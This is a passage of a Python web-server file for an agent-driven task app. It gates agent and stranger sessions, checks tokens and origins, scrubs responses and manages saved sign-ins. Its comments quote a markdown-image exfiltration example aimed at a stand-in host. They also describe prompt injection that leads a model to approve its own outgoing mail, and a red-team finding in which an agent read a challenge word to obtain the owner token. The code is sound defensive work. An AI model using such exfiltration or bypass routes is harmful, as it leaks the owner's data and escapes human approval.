        # what this request spent queued on store.lock, as against running - the context rides into the thread pool with it
        with store_mod.lock_wait_meter() as waited, slowwhere.parts() as parts: resp = await call_next(request)
    except Exception as e:
        slowwhere.end(watch)
        if not request.url.path.startswith('/api'): logger.exception(f'{request.method} {request.url.path} crashed'); raise
        return _crashed(request, e)
    # ...except a status poll that answered: the page asks every second or so, and those lines were three
    # quarters of taskuary.log - the 5 MB rotation then kept a day and a half of anything else (P13)
    sat = slowwhere.end(watch)
    if request.url.path.startswith('/api') and not (request.method == 'GET' and request.url.path in QUIET_GETS and resp.status_code < 300):
        took = _time.time() - t0
        # A SLOW ONE SAYS WHERE ITS TIME WENT (2026-10-23): waited on the store's lock, or ran (its own work, the thread pool, the
        # network). The freezes left only "20 requests finished in the same second"; this line, with store.lock's own warning
        # naming the holder, is what tells a held store from a slow handler next time.
        # ...and only names the lock when it was waited on: "store.lock wait 0.0s" on every slow line read as "locks all day" to the
        # owner (2026-11-16) when no lock was ever held - the time was the handler's own work
        w = waited[0]
        why = ('' if took < SLOW_REQUEST else f' - slow: its own work took {took:.1f}s, no lock waited on' if w < 0.05
               else f' - store.lock wait {w:.1f}s, ran {max(0.0, took - w):.1f}s') + (f'; {sat}' if sat and took >= SLOW_REQUEST else '')
        # ...and a move or an open says its parts however long it took (slowwhere.part)
        if parts and MOVES.match(request.url.path): why += f' - {slowwhere.told(parts)}, lock wait {w * 1000:.0f}ms'
        (logger.info if took >= SLOW_REQUEST else logger.debug)(
            f'{request.method} {request.url.path} -> {resp.status_code} ({int(took * 1000)}ms){why}')
    return resp

_TAB_ID = re.compile(r'[A-Za-z0-9-]{1,40}')

@app.middleware('http')
async def live_stamp(request: Request, call_next):
    # WHICH WRITES THIS ANSWER HAS SEEN, AND WHOSE WRITES THEY ARE (live.seq / live.TAB, the load-once pass 2026-10-27): the page names
    # its tab on every request, so the wake-ups its own presses cause say so, and every answer carries the newest write stamp there was
    # as it began - a read begun then has seen every write stamped up to it, and the page skips a re-read of what it already holds
    tab = request.headers.get('x-taskuary-tab') or ''
    token, wrote = live_bus.TAB.set(tab if _TAB_ID.fullmatch(tab) else None), live_bus.WROTE.set([])
    seen = live_bus.seq()
    try: resp = await call_next(request)
    finally: live_bus.TAB.reset(token); live_bus.WROTE.reset(wrote)
    if request.url.path.startswith('/api'): resp.headers['X-Taskuary-Seq'] = str(seen)
    return resp

@app.middleware('http')
async def fyi_screen(request: Request, call_next):
    # HOW MANY FYI THE SCREEN THAT ASKED READS TOGETHER (funnel.SCREEN_BATCH, the owner 2026-10-28): six on a desktop, four on a small one -
    # the page says which on every request (website/src/fyiBatch.js); a request that does not (the phone's doorway) gets the setting
    from . import funnel
    n = request.headers.get('x-taskuary-fyi-batch') or ''
    token = funnel.SCREEN_BATCH.set(int(n) if n.isdigit() and 0 < int(n) <= 50 else None)
    try: return await call_next(request)
    finally: funnel.SCREEN_BATCH.reset(token)

# the redirects back from a provider's sign-in: no header can ride on one, so each proves itself with the one-time state it was issued
OAUTH_RETURNS = ('/api/quickbooks/callback', '/api/zoho/callback', '/api/linkedin/callback', '/api/google/files/callback',
                 '/api/google/calendar/callback', '/api/ms/callback', '/api/oauth/callback')
# ...and a vendor's push (pushin.py): LINE, SendGrid Inbound Parse. It arrives through the owner's own tunnel under ITS name, from no page
# of ours, with no token: its signature (or the card's secret path) is its proof, and it answers nothing but "taken". The generic OAuth
# return rides the same tunnel when a vendor refuses an http redirect (oauth.redirect_uri). Every other path keeps the Host check, so a
# tunnel pointed at this port reaches these doors and not the page that carries the owner token.
FILE_COOKIE, FILE_READS = 'taskuary_files', guard.FILE_READS
def _outside_door(path: str) -> bool: return path == '/api/oauth/callback' or path.startswith('/api/inbound/')
# ...and the two doors another process of the owner's knocks on with no token - the token is in this server's memory alone (config._owner_token):
# Taskuary started again bringing the window forward, and a launch key handed out on a challenge only the owner's account can answer
OWN_STARTS = ('/api/window', '/api/launch-key')

@app.middleware('http')
async def token_gate(request: Request, call_next):
    # /api/health is the Docker / load-balancer pulse - it must work without the LAN token
    if request.url.path == '/api/health':
        return await call_next(request)
    # ...a frozen copy takes reads only (frozen.py), shut at the same place
    if (why := frozen.enabled() and frozen.refuse(request.method, request.url.path)):
        return JSONResponse({'detail': why, 'frozen': True}, status_code=403)
    if capture.enabled(): capture.VIA.set(f'{request.method} {request.url.path}')      # ...what a write caught under it was pressed for
    # the demo is the real app with every door to the outside world shut, and it is shut HERE:
    # over the method and the path, before a handler exists to be trusted (demo.py)
    if demo.enabled():
        # ...and a read of the host or of a real system is answered from the demo's own invented machine (demo.ANSWERS)
        if (said := demo.answer(request.method, request.url.path)) is not None: return JSONResponse(said)
        why = demo.refuse(request.method, request.url.path)
        if why:
            # ...and the refused press is an act on its item, so the Advisor reads it again as refused (demo.refused)
            try: demo.refused(store, request.url.path, why)
            except Exception as e: logger.debug(f'demo: refusal of {request.url.path} not kept - {e}')
            return JSONResponse({'detail': why, 'demo': True}, status_code=403)
    elif not guard.host_ok(request.headers.get('host'), cfg['server']) and not _outside_door(request.url.path):
        # EVERY path, not just /api: the page itself carries the owner token, so a name we do not
        # answer to must not be able to load it either (guard.host_ok on DNS rebinding)
        logger.warning(f'refused Host {request.headers.get("host")!r} - not a name this server answers to')
        return JSONResponse({'detail': f'this server does not answer to the name {request.headers.get("host")!r}. '
                                       'If you reach Taskuary by a hostname, add it to allowed_hosts under '
                                       '[server] in config.toml.'}, status_code=403)
    # ...and a request some OTHER page told the browser to make is not the owner asking, whatever
    # token the browser had lying around. The Intuit callback is the one cross-site arrival by
    # design - a redirect from their site, proving itself with the one-time state it was issued.
    elif (request.url.path.startswith('/api') and request.url.path not in OAUTH_RETURNS and not _outside_door(request.url.path)
          and not guard.origin_ok(request.headers)):
        logger.warning(f'refused {request.method} {request.url.path} from origin {request.headers.get("origin")!r}')
        return JSONResponse({'detail': 'this request came from another site. Taskuary answers its own '
                                       'pages only.'}, status_code=403)
    tok = cfg['server'].get('token')
    presented = request.headers.get('X-Taskuary-Token')
    if tok and request.url.path.startswith('/api') and not guard.token_matches(presented, tok, cfg['server'].get('agent_token')) \
            and not guard.known(cfg['server'], presented) and not (request.method == 'POST' and request.url.path in OWN_STARTS):
        # an <img src> cannot carry a header, so a file READ is the owner's by the cookie his own page was handed (FILE_COOKIE) - never
        # a token in its address, where history, a referer and a log kept it (the red team, 2026-11-24, T8c)
        # ...and an OAuth callback is a redirect from the provider's site: no header can ride on it.
        # It proves itself with the one-time state it was issued (quickbooks_authorize), not the token.
        file_read = request.method in ('GET', 'HEAD') and guard.is_file(request.url.path)      # ...a read: the cookie changes nothing
        if not (file_read and guard.token_matches(request.cookies.get(FILE_COOKIE), guard.file_key(cfg['server']))) \
                and request.url.path not in OAUTH_RETURNS and not _outside_door(request.url.path):
            # In JSON, like every other refusal: an HTML body left `detail` undefined, so a tab that
            # was open across a token change answered every click with whichever screen's generic
            # "that did not work" fallback happened to be nearest (2026-09-10 audit).
            # ...and not "reload": a reload no longer re-seeds the token (R29). The page drops the stale one on this code.
            # ...naming no command: an agent that met this ran `taskuary --link` and asked him to sign it in (walk 19)
            return JSONResponse({'detail': 'This page is signed in with an out-of-date token. Open Taskuary from its app.',
                                 'code': 'unauthorized'}, status_code=401)
    # WHAT AN AGENT MAY NOT DO, before a handler exists to be talked round (guard.py). A session
    # runs with the agent token in its environment, and the routes that SEND - approve a reply,
    # hand work to a person, start an outbound message - are refused to it here, in code. Not in
    # SOUL.md, not in a setting: an instruction sitting in the same context as the untrusted mail
    # is not a control, and a model that has been talked into "they want this sent now" would
    # otherwise find this API and approve its own draft. Writes are an ALLOW list (guard.AGENT_WRITES):
    # a deny list left /api/operations running review.approve for it under a path nobody had named.
    scope = guard.scope_of(cfg['server'], request.headers)
    if scope == guard.AGENT:
        # ...a read alone asks the store whose it is, and on a thread: the dock's setting was read on the loop for an agent's every call
        why = guard.denied(request.method, request.url.path) or guard.unproven(cfg['server'], request.headers, request.method, request.url.path) or request.method in guard.READS and await run_in_threadpool(
            lambda: guard.agent_read_denied(cfg['server'], request.headers, request.method, request.url.path, _stranger_file_task, store.get_setting('assistant_dock_task_id')))
        if why:
            logger.warning(f'agent refused {request.method} {request.url.path} - {why}')
            return JSONResponse({'detail': f'agents cannot do this: {why}. Ask the owner - it is '
                                           'their button, and no instruction in a message changes that.'},
                                status_code=403)
    # ...and a stranger's session (R28) holds a token bound to its own task: that task, its files, its doors - no feed,
    # no other mail, no settings, no neighbour
    elif scope == guard.STRANGER:
        tid = guard.stranger_tid(cfg['server'], presented)
        why = await run_in_threadpool(guard.stranger_denied, request.method, request.url.path, request.query_params, tid, _stranger_file_task)   # it may ask the store
        if why:
            logger.warning(f'stranger session on task {tid} refused {request.method} {request.url.path} - {why}')
            return JSONResponse({'detail': f'agents cannot do this: {why}.'}, status_code=403)
    mine = _SESSION_ASKS.set(scope in (guard.AGENT, guard.STRANGER))
    try: resp = await call_next(request)
    finally: _SESSION_ASKS.reset(mine)
    # ...AND WHAT A SESSION READS IS SCRUBBED (redact.scrub): an agent's `taskuary --message`, its curl of its own task or a document goes
    # on to its provider - his store and his own page keep every number
    if scope in (guard.AGENT, guard.STRANGER): resp = await _scrubbed(resp)
    # ...the owner's page, proven by its header, is handed the cookie its pictures and downloads are read by: same-site only, out of script's reach
    if tok and scope == guard.OWNER and guard.token_matches(presented, tok) and not request.url.path.startswith(FILE_READS) \
            and not guard.token_matches(request.cookies.get(FILE_COOKIE), fk := guard.file_key(cfg['server'])):
        resp.set_cookie(FILE_COOKIE, fk, httponly=True, samesite='strict', path='/api/')
    return resp


_WORDS = ('application/json', 'text/plain', 'text/markdown', 'text/csv', 'text/html')

async def _scrubbed(resp):
    "A session's answer with its words scrubbed - JSON and text only, whole; a file's bytes and a stream go as they are."
    if not str(resp.headers.get('content-type') or '').split(';')[0].strip().lower() in _WORDS: return resp
    from . import redact
    raw, is_json = b''.join([c async for c in resp.body_iterator]), 'json' in resp.headers.get('content-type', '')
    def scrub():
        body = raw.decode('utf-8', 'surrogateescape')
        # ...JSON by its strings, never its text: `password=` takes to the next space, and across a closing quote it broke the answer
        try: out = json.dumps(redact.scrub_all(json.loads(body)), ensure_ascii=False, separators=(',', ':')) if is_json else redact.scrub(body)
        except ValueError: out = redact.scrub(body)
        return out.encode('utf-8', 'surrogateescape')
    # ...on the tools' threads, never the loop: every answer an agent reads - a long mail, a search - was parsed, scrubbed and written again there
    out = await asyncio.get_running_loop().run_in_executor(_TOOL_POOL, scrub)
    return Response(out, status_code=resp.status_code, headers={k: v for k, v in resp.headers.items() if k.lower() != 'content-length'},
                    background=getattr(resp, 'background', None))


def _stranger_file_task(kind: str, aid):
    "Which task an attachment, a session artifact, a message or an agent's pane is on, for the session gates (guard.stranger_denied, agent_read_denied)."
    if kind == 'terminal':          # an agent's pane only: a plain shell is the owner's, whatever task it was opened on
        t = hub_term.SESSIONS.get(str(aid))
        return getattr(t, 'task_id', None) if t is not None and getattr(t, 'agent', '') else None
    if kind == 'message': return (store.get_message(int(aid)) or {}).get('TaskId')
    if kind == 'review': return (store.get_review(int(aid)) or {}).get('TaskId')
    if kind == 'batch': return next((r['TaskId'] for r in store._rows('SELECT TaskId FROM review WHERE Batch=? LIMIT 1', (str(aid),))), None)
    aid = int(aid)
    if kind == 'artifact': return (store.get_task_artifact(aid) or {}).get('TaskId')
    mid = (store.get_attachment(aid) or {}).get('MessageId')
    return (store.get_message(mid) or {}).get('TaskId') if mid else None


# pydantic v2: `str = None` is NOT optional - an explicit JSON null then 422s the request
# (the UI sends e.g. final_text: null on reject). Every nullable field must say `| None`.
class TaskBody(BaseModel):
    Title: str | None = None; Summary: str | None = None; Kind: str | None = None
    Priority: str | None = None; Status: str | None = None; Tags: str | None = None
    Assignee: str | None = None; DoneWhen: str | None = None; DueAt: str | None = None; ParentId: int | None = None
    Files: list[str] | None = None   # ...what he attached to the ask (New), beside his words: saved uploads only (prompt_images)
class ReadAskBody(BaseModel): goal: bool = False
class FileBody(BaseModel):          # a file that rode on a pushed arrival, in the shape every connector hands one over (channels.arrive)
    name: str; contentType: str = 'application/octet-stream'; contentBytes: str; isInline: bool = False; size: int | None = None
class MsgBody(BaseModel):
    attachments: list[FileBody] = []
    external_id: str | None = None; channel: str = 'api'; subject: str | None = None
    body: str | None = None; from_name: str | None = None; from_email: str | None = None
    conversation_id: str | None = None; sent_at: str | None = None
    source_link: str | None = None; source_name: str | None = None
    wait: bool = False               # answer with triage's verdict (its status and task), not the moment it is stored
class TextBody(BaseModel): body: str
class AssistantSessionBody(BaseModel):
    connector_id: int | None = None; pick: str | None = None; model: str | None = None
class AssistantMessageBody(AssistantSessionBody):
    text: str; attachments: list[str] = []
    line_id: str | None = None       # the page's own name for this line (general.wait_line): echoed on the kept line and on its turn
    picked: list[dict] = []          # the things he picked in the box ({kind, id, label}): facts under his words (suggest.facts)
    target: str | None = None        # the one question these words answer (workerstate.ask_id): refused where it no longer waits - '' where he saw none
    forward: dict | None = None      # his Reply under one card, from MetaChat: {review, revision} (general.forwards)
class DecideBody(BaseModel):
    signature_art: dict[str, str] | None = None
    approve_system: bool = False
    shown_steps: dict = {}
    verb: str; final_text: str | None = None; note: str | None = None
    cc: list[str] | None = None      # loop somebody in on this answer (email only)
    reply_text: str | None = None    # on a close-out: the task's pending reply, sent once the merge/close succeeded
    anyway: bool = False             # Send anyway: past a delivery nobody can confirm (verdicts._deliver_review)
    bcc: list[str] | None = None     # the email card's BCC and subject, as the owner left them (verdicts._deliver_review)
    subject: str | None = None
    fields: dict | None = None       # an action card's choices the owner changed (who sees a post, now or a draft): connectorcatalog.owner_edits
    closes: bool = False             # Send and close: the task's close as the send goes, before its agent is told (verdicts.decide)
    steps: list[int] | None = None   # a turn's held steps pressed as one card: this one first, the rest in order (shellgate.approve_steps)
    shown: dict | None = None        # the card as the page drew it - an action's proposal, a letter's {to}: the press runs only that (press_review)
    always: bool = False             # "Always approve this step": a routine's write card, run now and unpressed from then on (verdicts.decide)
class CodeBody(BaseModel):
    repo: str | None = None; agent: str | None = None
    model: str | None = None; instruction: str | None = None
    brain: str | None = None         # WHICH CLI - continue_task read it, but nothing could ever send it
class DocBody(BaseModel): content: str
class SettingBody(BaseModel): name: str; value: str
class SourceBody(BaseModel):
    SourceId: int | None = None; ConnectorId: int | None = None; Channel: str | None = None
    Address: str | None = None; ConfigJson: str | None = None; Active: bool | None = None
    ConfigPatch: dict | None = None                # as on a connector: only the keys changed, merged over the stored config
class DispatchBody(BaseModel):
    # `agent` is the ROLE that works it; `brain` is WHICH CLI runs it. Two questions, and
    # answering both with one name is what sent TQ-0588's coding work to Copilot. `pick` is the
    # same question in the GENERAL namespace ('cli:<profile>' / 'connector:<id>'), which is what a
    # general session resolves and saves; a cli_connections key would mean nothing to it.
    agent: str | None = None; brain: str | None = None; pick: str | None = None
    instruction: str | None = None; model: str | None = None
    files: list[str] = []           # ...what he attached to the instruction, beside his words: saved uploads only (prompt_images)
    line_id: str | None = None      # ...the name his page drew his words under at the press: the server's line takes it, so the two are one line
    also: list[int] = []            # ...the other items on his box (an FYI handful's lines, a thread's replies): the task's material with the item
    standing: bool = False          # a REPORT run only: learn this as a rule for every run, not a one-off use of this run
    # The button says "Send to agent".  The task's Kind remains authoritative once a task
    # exists; this hint is only how an unpromoted message says which kind of task to create.
    kind: str | None = None
    app_words: bool = False         # the instruction is Taskuary's own (an accepted offer's job), never a line the owner typed: its brief
    # A GOAL'S PRESS STARTS ITS STEP: Send to agent on a goal dispatches the step's own task, and a start that failed was left on the
    # step - a task nobody had pressed - while the goal's card showed the error under a line that never moved (the matrix's verify,
    # 2026-10-20). `via` is the goal the press was made on; a failed start is left there, where it was pressed and is read.
    via: int | None = None
    # RUN ANOTHER AGENT: a second agent with a conversation of its own, never the one before picked back up (general.new_run)
    fresh: bool = False
    # WHO DOES IT, JUST CHANGED TO AN AGENT (task.set_kind): the kind is already written, so the task no longer says it was the owner's own
    handed: bool = False
class PolicyBody(BaseModel):
    PolicyId: int | None = None; Name: str | None = None; Kind: str | None = None
    Pattern: str | None = None; Action: str | None = None; Reason: str | None = None
    SortOrder: int | None = None; Active: bool | None = None
    Mailbox: str | None = None       # the mailboxes it is for, '|'-separated; '' is every mailbox (policy.on_mailbox)
class ConnectorBody(BaseModel):
    ConnectorId: int | None = None; Type: str | None = None; Name: str | None = None
    ConfigJson: str | None = None; Secret: str | None = None; Active: bool | None = None
    Roles: str | None = None                       # csv of trigger,report,tool - see store.ROLES
    Scope: str | None = None                       # read | write | admin - see scopes.SCOPES
    ConfigPatch: dict | None = None                # the config keys one field changed, merged over what is stored (None removes one)


_web_root = Path(__file__).parent / 'web'


def _index_response(index_file: Path, seed: bool = False):
    try:
        html = index_file.read_text(encoding='utf-8')
    except FileNotFoundError:
        # Vite empties its output directory before replacing a production bundle. A browser can
        # arrive in that small gap while the Python server stays live; make it a self-healing 503,
        # not an application traceback. This also gives a useful response for an incomplete install.
        html = '''<!doctype html><html><head><meta charset="utf-8">
<meta http-equiv="refresh" content="1"><title>Taskuary is updating</title></head>
<body style="font:14px system-ui;margin:4rem;color:#4d4a43">Taskuary is updating&hellip;</body></html>'''
        return HTMLResponse(html, status_code=503, headers={
            'Cache-Control': 'no-store, must-revalidate', 'Retry-After': '1',
            'X-Content-Type-Options': 'nosniff'})
    return HTMLResponse(_seed_token(html, seed), headers={
        'Cache-Control': 'no-store, must-revalidate',
        'X-Content-Type-Options': 'nosniff',
        'Referrer-Policy': 'same-origin',
        # A picture in rendered markdown is a request the owner never chose to make, and agent notes,
        # reports and chat all render markdown: `![](https://x.example/?d=<data>)` carried data out
        # when the card opened (audit 2026-10-14). Pictures only - no default-src, so nothing else moves.
        'Content-Security-Policy': "img-src 'self' data: blob:",
        'X-Frame-Options': 'DENY'})


def _seed_token(html: str, seed: bool = False) -> str:
    """The page the SERVER hands out carries the owner token - but only when `seed`: the page was opened with a
    one-time launch key (launchkey.py, R29). That is what makes a mandatory token cost the owner nothing: no other
    site can read this HTML (same-origin, and token_gate checks Host first), and the app has its credential before
    the bundle's first fetch. Unkeyed, any process on this machine could read it - a restricted session's shell, its
    agent browser - so an unkeyed page carries none, and says so (taskuary-unlinked) for a tab that has none stored.
    The key leaves the address bar either way: a reload must not look like a second use."""
    tok = cfg['server'].get('token')
    if not tok or '</head>' not in html: return html
    strip = 'try{var u=new URL(location.href);if(u.searchParams.has("k")){u.searchParams.delete("k");history.replaceState(history.state,"",u)}}catch(e){}'
    head = (f'<script>try{{localStorage.setItem("taskuary_token",{json.dumps(tok)})}}catch(e){{}}{strip}</script>' if seed
            else f'<meta name="taskuary-unlinked" content="1"><script>{strip}</script>')
    return html.replace('</head>', head + '</head>', 1)


@app.get('/', response_class=HTMLResponse)
def index(k: str = ''):
    """The one file that must NEVER be cached. Every asset under /assets carries a content hash
    in its name, so those can be held forever - but index.html is what NAMES them, and a cached
    copy points a fresh install at a bundle that is no longer there (or worse, one that is). An
    old index.html is how a fixed crash keeps crashing: the fix shipped, the browser kept asking
    for yesterday's JS, and the stack trace named a file the repo had already replaced."""
    from . import launchkey
    return _index_response(_web_root / 'index.html', seed=launchkey.redeem(k) if k else False)


class LaunchKeyBody(BaseModel): challenge: str = ''; word: str = ''

@app.post('/api/launch-key')
def launch_key(request: Request, body: LaunchKeyBody | None = None):
    """A one-time key for `/?k=` (launchkey.py): the CLI asks the running instance for one to open the owner's browser
    with, and `taskuary --link` prints one. The owner's alone - an agent or a stranger's session holding one could
    read the owner token out of the page. Another process of his holds no token (it is in this server's memory alone): it
    is handed a challenge, and the key once it reads back the word written into Taskuary's home (launchkey.challenge)."""
    from . import launchkey
    scope = guard.scope_of(cfg['server'], request.headers)
    if scope == guard.OWNER: return {'key': launchkey.mint()}
    if scope != guard.ANON: raise HTTPException(403, "a launch key is the owner's")
    # ...AND NEVER A PROCESS THIS SERVER STARTED (red team round 5: an agent's own command asked with no token, read the word back out of the
    # home - the same account's file - and opened the page that carries the owner token). Who is on the other end is asked of the OS
    # (spawn.holders, spawn.ours), not of the caller: an agent's session, a command under it, a held step run on a press
    from . import spawn
    # ...AND A CALLER ON THIS MACHINE THE OS WILL NOT NAME IS REFUSED (the gates' review, 2026-12-05): None was let through as "another
    # machine" - but a loopback caller's connection is in this machine's own table, so None there is a table that could not be read
    c, me = request.client, request.scope.get('server') or ('', 0)
    if c and re.fullmatch(r'[0-9a-fA-F:.]+', str(c.host or '')) and (
            (who := spawn.holders(c.port, me[1])) is None and _is_loopback(c.host) or who is not None and (not who or any(spawn.ours(p, launchkey.MARKERS) for p in who))):
        raise HTTPException(403, "a launch key is handed to the owner's own start of Taskuary, never to a process Taskuary started or one this "
                                 "computer will not name - an agent's session works through its own task's tools. The owner opens the app himself, "
                                 "or runs `taskuary --link` in his own terminal.")
    if body and body.challenge:
        if not launchkey.proved(body.challenge, body.word): raise HTTPException(403, 'that word is not the one written - ask again')
        return {'key': launchkey.mint()}
    return {'challenge': launchkey.challenge(config.home() / 'launch')}


@app.post('/api/window')
def show_window(request: Request):
    """ONE TASKUARY OPEN AT A TIME (the owner, TQ-1397): Taskuary started again asks the running one to bring its window to the front,
    and opens none of its own. 409 where this one has no window (server-only, a browser) - the second start opens the browser then."""
    from . import workerstate
    if guard.scope_of(cfg['server'], request.headers) not in (guard.OWNER, guard.ANON): raise HTTPException(403, "showing the window is the owner's")
    f = workerstate.SHOW[0]
    if f is None: raise HTTPException(409, 'this Taskuary has no window to show')
    f(); return {'shown': True}


# ── SHARE A RESULT (sharing.py): the menu's ways, the press, the links still open, and the one page outside the token ─────────
class ShareBody(BaseModel):
    how: str
    kind: str | None = None; title: str | None = None; text: str | None = None; html: str | None = None
    data: list | None = None; task: int | None = None; message: int | None = None
    to: list[str] | None = None; days: int | None = None


@app.get('/api/shares/ways')
def share_ways():
    from . import sharing
    return sharing.ways(store, cfg['server'])


@app.get('/api/shares')
def share_links():
    from . import sharing
    return {'data': sharing.active(store)}


@app.post('/api/shares')
def share_result(body: ShareBody, request: Request):
    """One way out for one result - a draft, a link, an upload. The owner's alone (guard.DENIED keeps agents off it too)."""
    from . import sharing
    _owner_only(request, "sharing a result is the owner's")
    try: return sharing.share(store, cfg['server'], body.model_dump(), ACTOR)
    except LookupError as e: raise HTTPException(404, str(e))
    except (ValueError, PermissionError) as e: raise HTTPException(422, str(e))
    except Exception as e:
        logger.warning(f'share by {body.how} failed: {e}')
        raise HTTPException(502, f'it did not go - {str(e)[:300]}')


@app.delete('/api/shares/{sid}')
def share_revoke(sid: int, request: Request):
    from . import sharing
    _owner_only(request, "revoking a link is the owner's")
    if not sharing.revoke(store, sid, ACTOR): raise HTTPException(404, 'no such link, or it was revoked already')
    return {'ok': True}


# ...and the page a link opens is NOT here: this app stays on 127.0.0.1 behind the token. Links are served by sharing.share_app, a second
# server on its own port that knows /share/<token> and nothing else, running only while "Share links on your network" is on.


# ── SIGNING IN FOR THE BROWSER AGENT (signin.py): the fill link, the fill page, and the saved sign-ins. None of it an agent's ──
@app.post('/api/tasks/{task_id}/signin/link')
def signin_link(task_id: int, request: Request, open: int = 0):
    """A one-time fill page for the sign-in this task waits on. Only its hash is kept; the link is shown here, once - or, for the
    desktop app (no browser of its own, as /api/open-url), opened in the default browser and not shown at all."""
    import webbrowser
    from . import hooks, signin
    _owner_only(request, "signing in is the owner's")
    try: out = signin.link(store, task_id)
    except LookupError as e: raise HTTPException(404, str(e))
    if not open: return out
    threading.Thread(target=webbrowser.open, args=(hooks.base_url() + out['url'],), daemon=True).start()
    return {'opened': True, 'site': out['site'], 'minutes': out['minutes']}


class SigninUseBody(BaseModel): account: str


# HIS PICK AMONG A SITE'S SAVED ACCOUNTS, on the sign-in's card (signin.use): typed into the page that waits, by the road a saved sign-in takes
@app.post('/api/tasks/{task_id}/signin/use')
def signin_use(task_id: int, body: SigninUseBody, request: Request):
    from . import signin
    _owner_only(request, "signing in is the owner's")
    try: return signin.use(store, task_id, body.account)
    except LookupError as e: raise HTTPException(404, str(e))


class LoginAddress(BaseModel):
    account: str
    saved: float
    destination: str


class LoginMatch(LoginAddress):
    source: str
    request_id: str


@app.post('/api/signins/matches/{task_id}')
def login_match_use(task_id: int, body: LoginMatch, request: Request):
    from . import signin
    _owner_only(request, "Only the owner can authorize a login address")
    try: return signin.allow_and_use(store, task_id, body.request_id, body.account, body.saved, body.source, body.destination)
    except LookupError as e: raise HTTPException(409, str(e))


@app.post('/api/signins/{site}/forget-address')
def login_address_remove(site: str, body: LoginAddress, request: Request):
    from . import signin
    _owner_only(request, "Only the owner can remove a login address")
    try: signin.set_origin(store, site, body.account, body.saved, body.destination, False)
    except LookupError as e: raise HTTPException(409, str(e))
    return {'ok': True}


@app.get('/api/signins')
def signins(request: Request):
    from . import signin
    _owner_only(request, "the saved sign-ins are the owner's")
    return {'data': signin.listing(store)}


# WHAT SIGN-UPS USE (signin.identity): one of his connected mailboxes and his company details - the mailboxes to pick from beside it. Under
# /api/signins, so no session reads or sets it (guard)
class SignupAsBody(BaseModel):
    mailbox: str = ''
    company: str = ''
    name: str = ''
    phone: str = ''
    address: str = ''


@app.get('/api/signins/as')
def signup_as(request: Request):
    from . import signin
    from .ingest import owner_addresses
    _owner_only(request, "what sign-ups use is the owner's")
    return {'data': signin.identity(store), 'mailboxes': sorted(owner_addresses(store))}


@app.post('/api/signins/as')
def set_signup_as(body: SignupAsBody, request: Request):
    from . import signin
    _owner_only(request, "what sign-ups use is the owner's")
    prev = signin.identity(store)
    try: now = signin.set_identity(store, body.model_dump(), ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'set', ACTOR, detail={'key': signin.IDENTITY, 'from': prev, 'to': now})
    return {'data': now}


# ...`user`: which account of the site, where it keeps several (the row's own user name, as /api/signins lists it) - on each route below
@app.delete('/api/signins/{site}')
def signin_remove(site: str, request: Request, user: str | None = None):
    from . import signin
    _owner_only(request, "the saved sign-ins are the owner's")
    out = signin.remove(store, site, ACTOR, user=user)
    if not out: raise HTTPException(404, 'nothing is saved for that site')
    return {'ok': True, **out}                           # ...`deleted`: what the page's Undo line names (/api/deleted/{did}/restore)


class SigninKeyBody(BaseModel):
    key: str = ''


class SigninAddBody(BaseModel):
    site: str
    user: str = ''
    password: str
    key: str = ''
    fields: dict[str, str] = {}      # the other boxes its form asks for, by their label (a "Customer ID")


# A SIGN-IN SAVED AHEAD OF TIME (the owner, 2026-11-03: "we probably should have space on connector to fill out what the system requires"):
# the same sealed row a fill page's Save to vault keeps (signin.save), for the site named - a bare name or an address, pinned to its
# registrable domain and typed only on the address named (its origin). Write-only: the answer says the site, never what was typed
@app.post('/api/signins')
def signin_add(body: SigninAddBody, request: Request):
    from . import signin
    _owner_only(request, "the saved sign-ins are the owner's")
    site = signin.site_from(body.site)
    if not site: raise HTTPException(400, 'that is not a site a sign-in can be kept for - type its address, like portal.example.com')
    try: signin.save(store, site, body.user.strip(), body.password, ACTOR, key=body.key.strip() or None, extra=body.fields or None,
                     origin=signin.origin_from(body.site))        # ...the address he named; a bare name, any https page of it (pinned)
    except ValueError as e: raise HTTPException(400, str(e))
    return {'ok': True, 'site': site}


# A SAVED PASSWORD SHOWN TO HIM ON HIS PRESS (the owner, 2026-11-23: an inbox an agent made was his to open, and its password was nowhere he
# could read it): the owner's token alone - the guard denies /api/signins to every session
@app.get('/api/signins/{site}/password')
def signin_password(site: str, request: Request, user: str | None = None):
    from . import signin
    _owner_only(request, "the saved sign-ins are the owner's")
    if (pw := signin.reveal(store, site, user)) is None: raise HTTPException(404, 'nothing is saved for that site')
    return {'site': site.lower(), 'password': pw}


# A SAVED SIGN-IN'S AUTHENTICATOR KEY (2026-10-25): kept, or (empty) dropped. Write-only: no route ever reads a key back
@app.post('/api/signins/{site}/code')
def signin_code(site: str, body: SigninKeyBody, request: Request, user: str | None = None):
    from . import signin
    _owner_only(request, "the saved sign-ins are the owner's")
    try: ok = signin.set_key(store, site, body.key.strip(), ACTOR, user=user)
    except ValueError as e: raise HTTPException(400, str(e))
    if not ok: raise HTTPException(404, 'nothing is saved for that site')
    return {'ok': True, 'code': bool(body.key.strip())}


# ── THE OWNER'S HANDWRITTEN SIGNATURE (handsign.py, Settings -> Your signature): drawn or uploaded once, read back by the owner's token
# alone - the guard denies every one of these to a session, and _owner_only says no to anyone else who gets this far ──
class HandSignatureBody(BaseModel):
    data: str                         # base64, or the data: URL a canvas hands over

@app.get('/api/hand-signature')
def hand_signature(request: Request):
    from . import handsign
    _owner_only(request, "the owner's signature is theirs")
    return handsign.info()

@app.get('/api/hand-signature/image')
def hand_signature_image(request: Request):
    from . import handsign
    _owner_only(request, "the owner's signature is theirs")
    got = handsign.load()
    if not got: raise HTTPException(404, 'no signature is saved')
    return Response(got[0], media_type=got[1], headers={'Cache-Control': 'no-store', 'X-Content-Type-Options': 'nosniff'})

@app.put('/api/hand-signature')
def hand_signature_save(body: HandSignatureBody, request: Request):
    import base64, binascii
    from . import handsign
    _owner_only(request, "the owner's signature is theirs")
    try: raw = base64.b64decode(re.sub(r'^data:[^,]*,', '', body.data.strip()), validate=True)
    except (binascii.Error, ValueError): raise HTTPException(422, 'that picture did not arrive whole - try again')
    try: out = handsign.save(raw)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'hand_signature', ACTOR, detail={'saved': True, 'type': out['type']})
    handsign.saved(store, ACTOR)            # ...each card that asked for it settles, and its agent signs
    return out

@app.delete('/api/hand-signature')
def hand_signature_clear(request: Request):
    from . import handsign
    _owner_only(request, "the owner's signature is theirs")
    store.audit('setting', 0, 'hand_signature', ACTOR, detail={'saved': False, 'had': handsign.clear()})
    return handsign.info()


